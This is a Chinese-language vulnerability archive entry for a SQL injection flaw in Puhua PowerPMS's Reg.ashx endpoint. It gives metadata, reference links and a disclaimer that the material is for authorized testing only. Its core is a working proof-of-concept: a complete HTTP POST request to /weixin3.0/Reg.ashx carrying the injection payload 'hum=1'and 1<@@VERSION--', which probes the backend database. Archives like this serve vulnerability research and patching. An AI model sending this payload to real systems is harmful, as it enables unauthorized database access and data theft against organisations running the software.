---
title: 普华 PowerPMS Reg.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: powerpms
published: '2025-09-29'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1972486653708734464
biupoc_url: https://poc.biu.life/ti/nsdvKu9F12XYNlH9lExN8EXrBBETpJorutybc_bf0RHesO4ZB1owb0tey_dnCTcfA7vhQ4sxr7NyPZqDok_CWUc
references:
- https://cn-sec.com/archives/4769656.html
- https://cn-sec.com/archives/4613249.html
- https://mrxn.net/jswz/powerpms-Reg-sqli.html
- https://cn-sec.com/archives/4587267.html
- https://www.ddpoc.com/DVB-2025-10274.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/6
---

# 普华 PowerPMS Reg.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nsdvKu9F12XYNlH9lExN8EXrBBETpJorutybc_bf0RHesO4ZB1owb0tey_dnCTcfA7vhQ4sxr7NyPZqDok_CWUc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：powerpms
- **收录日期**：2025-09-29
- **PoC 状态**：Public

## 描述

普华 PowerPMS Reg.ashx SQL注入漏洞

## PoC

```http
POST /weixin3.0/Reg.ashx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 23
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

hum=1'and 1<@@VERSION--
```

独立文件：[`pocs/2025/2025_普华-powerpms-reg-ashx-sql注入漏洞.http`](../../pocs/2025/2025_普华-powerpms-reg-ashx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1972486653708734464
- https://cn-sec.com/archives/4769656.html
- https://cn-sec.com/archives/4613249.html
- https://mrxn.net/jswz/powerpms-Reg-sqli.html
- https://cn-sec.com/archives/4587267.html
- https://www.ddpoc.com/DVB-2025-10274.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/6
